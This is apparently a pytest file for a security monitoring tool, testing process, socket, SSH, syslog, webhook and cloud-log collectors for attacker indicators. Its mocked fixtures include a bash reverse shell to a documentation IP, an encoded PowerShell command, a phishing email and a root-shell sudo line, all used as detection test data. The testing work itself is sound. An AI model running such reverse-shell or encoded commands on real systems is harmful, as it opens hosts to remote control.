import json
import os
import socket
import stat
import time
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

from fastapi.testclient import TestClient

from src.api import app
from src.collectors.cloud_collector import collect_aws_cloudtrail, collect_azure_activity_logs
from src.collectors.host_scraper import collect_live_host_telemetry, collect_network_sockets, collect_processes
from src.collectors.live_ingest import (
    SyslogUDPReceiver,
    clear_live_buffer,
    get_live_buffer,
    ingest_webhook_events,
)
from src.collectors.ssh_collector import collect_remote_ssh_telemetry, parse_ss_output
from src.collectors.watch_folder import scan_watch_folder


def test_host_scraper_processes_and_sockets_mocked():
    ps_output = (
        "PID USER COMMAND\n"
        "100 root /usr/sbin/sshd -D\n"
        "999 bob powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=\n"
    )
    lsof_output = (
        "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\n"
        "sshd 100 root 3u IPv4 0x1 0t0 TCP 192.168.1.10:22->185.220.101.5:55122 (ESTABLISHED)\n"
        "python 200 uday 4u IPv4 0x2 0t0 TCP 127.0.0.1:8501 (LISTEN)\n"
    )

    def fake_run(cmd, timeout=8):
        if cmd[0] == "ps":
            return 0, ps_output, ""
        if cmd[0] == "lsof":
            return 0, lsof_output, ""
        return 1, "", ""

    with patch("src.collectors.host_scraper.platform.system", return_value="Linux"), \
         patch("src.collectors.host_scraper._run_cmd", side_effect=fake_run):
        procs, p_warn = collect_processes()
        socks, s_warn = collect_network_sockets()
        assert p_warn is None and s_warn is None
        assert len(procs) == 2
        assert procs[0].ioc_detected == "powershell"  # suspicious prioritized first
        assert any(s.ioc_detected == "185.220.101.5" for s in socks)


def test_live_host_telemetry_smoke():
    res = collect_live_host_telemetry(include_processes=True, include_sockets=True, include_logs=False)
    assert res["sources"]["processes"] > 0
    assert "artifacts" in res


def test_watch_folder_deduplication_and_detection(tmp_path):
    watch_dir = tmp_path / "drop"
    watch_dir.mkdir()
    state_file = str(tmp_path / "state.json")

    eml = watch_dir / "alert.eml"
    eml.write_text(
        "From: attacker@evil.com\nTo: sec@corp.local\nSubject: Reset\n\nClick https://evil-phish.example/auth\n"
    )

    scan1 = scan_watch_folder(str(watch_dir), state_file=state_file, auto_investigate=False)
    assert len(scan1["new_files"]) == 1
    assert any(a.ioc_detected == "https://evil-phish.example/auth" for a in scan1["artifacts"])

    # Second scan with no new files should skip already-processed artifact
    scan2 = scan_watch_folder(str(watch_dir), state_file=state_file, auto_investigate=False)
    assert scan2["new_files"] == []


def test_webhook_ingest_and_syslog_udp_receiver():
    clear_live_buffer()
    out = ingest_webhook_events([
        {
            "host": "prod-api-01",
            "user": "deploy",
            "source": "auditd",
            "message": "sudo: deploy : COMMAND=/bin/bash -i",
            "src_ip": "198.51.100.77",
        }
    ])
    assert out["ingested_events"] == 1
    assert out["sigma_alerts"] >= 1
    assert len(get_live_buffer()) >= 2

    # Spin up UDP Syslog receiver on ephemeral localhost port
    receiver = SyslogUDPReceiver(host="127.0.0.1", port=0)
    port = receiver.start()
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.sendto(b"<38>Oct 12 15:00:00 web-01 sshd[44]: Failed password for root from 203.0.113.88 port 22", ("127.0.0.1", port))
        sock.close()
        time.sleep(0.25)
    finally:
        receiver.stop()

    buf = get_live_buffer(limit=20)
    assert any("203.0.113.88" in str(item.get("ioc_detected") or "") for item in buf)


def test_api_live_collector_endpoints(tmp_path):
    clear_live_buffer()
    client = TestClient(app)

    resp = client.post(
        "/api/v1/ingest/webhook",
        json={"host": "db-01", "user": "ops", "message": "AWS StopLogging invoked from 185.220.101.9"},
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["ingested_events"] == 1
    assert data["sigma_alerts"] >= 1

    feed = client.get("/api/v1/live/telemetry").json()
    assert feed["count"] >= 2

    drop = tmp_path / "api_drop"
    drop.mkdir()
    (drop / "auth.log").write_text("Oct 12 10:00:00 h1 sudo: u1 : USER=root ; COMMAND=/bin/bash -i\n")
    wresp = client.post(f"/api/v1/live/watch-scan?watch_dir={drop}")
    assert wresp.status_code == 200
    assert wresp.json()["sigma_hits"] >= 1

    sresp = client.post("/api/v1/live/scrape?include_logs=false")
    assert sresp.status_code == 200
    assert sresp.json()["artifacts_count"] > 0

    dresp = client.delete("/api/v1/live/telemetry")
    assert dresp.status_code == 200
    assert client.get("/api/v1/live/telemetry").json()["count"] == 0

    sys_resp = client.get("/api/v1/system/status")
    assert sys_resp.status_code == 200
    sys_data = sys_resp.json()
    assert len(sys_data["sigma_rules"]) >= 5
    assert sys_data["yara_total_rules"] >= 7

    stix_resp = client.post(
        "/api/v1/stix",
        json={"artifacts": sresp.json()["artifacts"][:2], "report": "Ad-hoc check"},
    )
    assert stix_resp.status_code == 200
    assert stix_resp.json()["type"] == "bundle"


def test_ssh_collector_mocked_and_api():
    ss_out = (
        "Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"
        "tcp ESTAB 0 0 10.0.1.5:51234 198.51.100.44:4444 users:((\"bash\",pid=902,fd=3))\n"
        "tcp LISTEN 0 128 127.0.0.1:8000 0.0.0.0:* users:((\"uvicorn\",pid=101,fd=4))\n"
    )
    ss_arts = parse_ss_output(ss_out, "prod-web-02")
    assert len(ss_arts) == 2
    assert ss_arts[0].source_type == "HOST_NETSTAT"
    assert ss_arts[0].ioc_detected == "198.51.100.44"

    def _make_channel_result(out_text: str, rc: int = 0):
        stdout = MagicMock()
        stdout.read.return_value = out_text.encode("utf-8")
        stdout.channel.recv_exit_status.return_value = rc
        stderr = MagicMock()
        stderr.read.return_value = b""
        return None, stdout, stderr

    def fake_exec(cmd, timeout=12):
        if cmd.startswith("uname -s"):
            return _make_channel_result("Linux\nprod-web-02\n")
        if cmd.startswith("ps -eo"):
            return _make_channel_result(
                "PID USER COMMAND\n"
                "101 root /usr/sbin/sshd -D\n"
                "902 www-data bash -i >& /dev/tcp/198.51.100.44/4444 0>&1\n"
            )
        if cmd.startswith("lsof -i"):
            return _make_channel_result(
                "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\n"
                "bash 902 www-data 3u IPv4 0x1 0t0 TCP 10.0.1.5:51234->198.51.100.44:4444 (ESTABLISHED)\n"
            )
        if "/var/log/auth.log" in cmd:
            return _make_channel_result(
                "Oct 12 10:15:00 prod-web-02 sshd[441]: Failed password for root from 203.0.113.77 port 55221 ssh2\n"
                "Oct 12 10:16:00 prod-web-02 sudo: www-data : USER=root ; COMMAND=/bin/bash -i\n"
            )
        return _make_channel_result("", rc=1)

    mock_client = MagicMock()
    mock_client.exec_command.side_effect = fake_exec

    with patch("src.collectors.ssh_collector.paramiko.SSHClient", return_value=mock_client):
        res = collect_remote_ssh_telemetry(
            host="10.0.1.5",
            username="ubuntu",
            password="supersecret-ssh-password",
            include_processes=True,
            include_sockets=True,
            include_logs=True,
        )

    assert res["remote_os"] == "Linux"
    assert res["hostname"] == "prod-web-02"
    assert res["sources"]["processes"] == 2
    assert res["sources"]["network_sockets"] == 1
    assert res["sources"]["auth_security_logs"] == 2
    assert res["sources"]["sigma_matches"] >= 1
    iocs = {a.ioc_detected for a in res["artifacts"] if a.ioc_detected}
    assert "198.51.100.44" in iocs
    assert "203.0.113.77" in iocs
    mock_client.close.assert_called_once()

    client = TestClient(app)
    bad = client.post(
        "/api/v1/collect/ssh",
        json={"host": "bad host name!", "username": "ubuntu", "auto_investigate": False},
    )
    assert bad.status_code == 400

    with patch("src.api.collect_remote_ssh_telemetry", return_value=res):
        ok = client.post(
            "/api/v1/collect/ssh",
            json={
                "host": "10.0.1.5",
                "username": "ubuntu",
                "password": "supersecret-ssh-password",
                "auto_investigate": False,
            },
        )
    assert ok.status_code == 200
    body = ok.json()
    assert body["hostname"] == "prod-web-02"
    assert body["case_id"] is None
    assert body["artifacts_count"] == len(res["artifacts"])
    assert "supersecret-ssh-password" not in ok.text

    # Verify uploaded key is written with 0600 temp storage and scrubbed/deleted on both success and failure
    seen_key_paths: list[str] = []

    def fake_upload_collect(**kwargs):
        kp = kwargs.get("key_path")
        assert kp and os.path.isfile(kp)
        mode = stat.S_IMODE(os.stat(kp).st_mode)
        assert mode == 0o600
        seen_key_paths.append(kp)
        return res

    with patch("src.api.collect_remote_ssh_telemetry", side_effect=fake_upload_collect):
        up_ok = client.post(
            "/api/v1/collect/ssh/upload",
            files={"key_file": ("id_ed25519", b"-----BEGIN OPENSSH PRIVATE KEY-----\nTEMPSECRET\n", "application/octet-stream")},
            data={"host": "10.0.1.5", "username": "ubuntu", "key_passphrase": "key-pass-secret", "auto_investigate": "false"},
        )
    assert up_ok.status_code == 200
    assert up_ok.json()["hostname"] == "prod-web-02"
    assert len(seen_key_paths) == 1
    assert not os.path.exists(seen_key_paths[0])
    assert "TEMPSECRET" not in up_ok.text
    assert "key-pass-secret" not in up_ok.text

    def fake_upload_fail(**kwargs):
        seen_key_paths.append(kwargs["key_path"])
        raise RuntimeError("Simulated SSH connection failure")

    with patch("src.api.collect_remote_ssh_telemetry", side_effect=fake_upload_fail):
        up_err = client.post(
            "/api/v1/collect/ssh/upload",
            files={"key_file": ("id_rsa", b"-----BEGIN RSA PRIVATE KEY-----\nTEMPFAIL\n", "application/octet-stream")},
            data={"host": "10.0.1.5", "username": "ubuntu", "auto_investigate": "false"},
        )
    assert up_err.status_code == 502
    assert len(seen_key_paths) == 2
    assert not os.path.exists(seen_key_paths[1])


def test_cloud_collector_aws_and_azure_mocked_and_api():
    ct_events = {
        "Events": [
            {
                "CloudTrailEvent": json.dumps({
                    "eventTime": "2026-10-12T07:30:00Z",
                    "eventName": "CreateAccessKey",
                    "eventSource": "iam.amazonaws.com",
                    "sourceIPAddress": "198.51.100.99",
                    "userIdentity": {"userName": "dev-ops"},
                })
            },
            {
                "CloudTrailEvent": json.dumps({
                    "eventTime": "2026-10-12T07:32:00Z",
                    "eventName": "StopLogging",
                    "eventSource": "cloudtrail.amazonaws.com",
                    "sourceIPAddress": "203.0.113.55",
                    "userIdentity": {"userName": "attacker"},
                })
            },
        ]
    }
    captured_headers = {}

    def fake_aws_post(url, headers=None, data=None, timeout=15):
        captured_headers.update(headers or {})
        return SimpleNamespace(status_code=200, json=lambda: ct_events, text="")

    with patch("src.collectors.cloud_collector.requests.post", side_effect=fake_aws_post):
        aws_res = collect_aws_cloudtrail(
            access_key_id="AKIAIOSFODNN7EXAMPLE",
            secret_access_key="wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
            region="us-east-1",
        )

    assert aws_res["provider"] == "AWS CloudTrail"
    assert aws_res["raw_events_count"] == 2
    assert captured_headers.get("X-Amz-Target") == "CloudTrail_20131101.LookupEvents"
    assert "AWS4-HMAC-SHA256" in captured_headers.get("Authorization", "")
    assert any(a.source_type == "CLOUD_AWS_CLOUDTRAIL" for a in aws_res["artifacts"])
    assert any(a.ioc_detected == "203.0.113.55" for a in aws_res["artifacts"])

    def fake_azure_post(url, data=None, timeout=15):
        return SimpleNamespace(status_code=200, json=lambda: {"access_token": "az-tok-xyz"}, text="")

    def fake_azure_get(url, headers=None, params=None, timeout=15):
        assert headers["Authorization"] == "Bearer az-tok-xyz"
        return SimpleNamespace(
            status_code=200,
            json=lambda: {
                "value": [
                    {
                        "eventTimestamp": "2026-10-12T08:00:00Z",
                        "operationName": {"value": "Microsoft.Authorization/roleAssignments/write"},
                        "caller": "admin@corp.onmicrosoft.com",
                        "status": {"value": "Succeeded"},
                        "httpRequest": {"clientIpAddress": "185.220.101.9"},
                    }
                ]
            },
            text="",
        )

    with patch("src.collectors.cloud_collector.requests.post", side_effect=fake_azure_post), \
         patch("src.collectors.cloud_collector.requests.get", side_effect=fake_azure_get):
        az_res = collect_azure_activity_logs(
            subscription_id="11111111-2222-3333-4444-555555555555",
            tenant_id="aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee",
            client_id="ffffffff-1111-2222-3333-444444444444",
            client_secret="az-client-secret-value",
        )

    assert az_res["provider"] == "Azure Activity Logs"
    assert az_res["raw_events_count"] == 1
    assert any(a.source_type == "CLOUD_AZURE_ACTIVITY" for a in az_res["artifacts"])
    assert any(a.ioc_detected == "185.220.101.9" for a in az_res["artifacts"])

    client = TestClient(app)
    bad = client.post("/api/v1/collect/cloud", json={"provider": "gcp", "auto_investigate": False})
    assert bad.status_code == 400

    with patch("src.api.collect_aws_cloudtrail", return_value=aws_res):
        ok_aws = client.post(
            "/api/v1/collect/cloud",
            json={
                "provider": "aws",
                "aws_access_key_id": "AKIAIOSFODNN7EXAMPLE",
                "aws_secret_access_key": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
                "auto_investigate": False,
            },
        )
    assert ok_aws.status_code == 200
    assert ok_aws.json()["provider"] == "AWS CloudTrail"
    assert "wJalrXUtnFEMI" not in ok_aws.text

    with patch("src.api.collect_azure_activity_logs", return_value=az_res):
        ok_az = client.post(
            "/api/v1/collect/cloud",
            json={
                "provider": "azure",
                "azure_subscription_id": "11111111-2222-3333-4444-555555555555",
                "azure_bearer_token": "az-tok-xyz",
                "auto_investigate": False,
            },
        )
    assert ok_az.status_code == 200
    assert ok_az.json()["provider"] == "Azure Activity Logs"
    assert "az-tok-xyz" not in ok_az.text
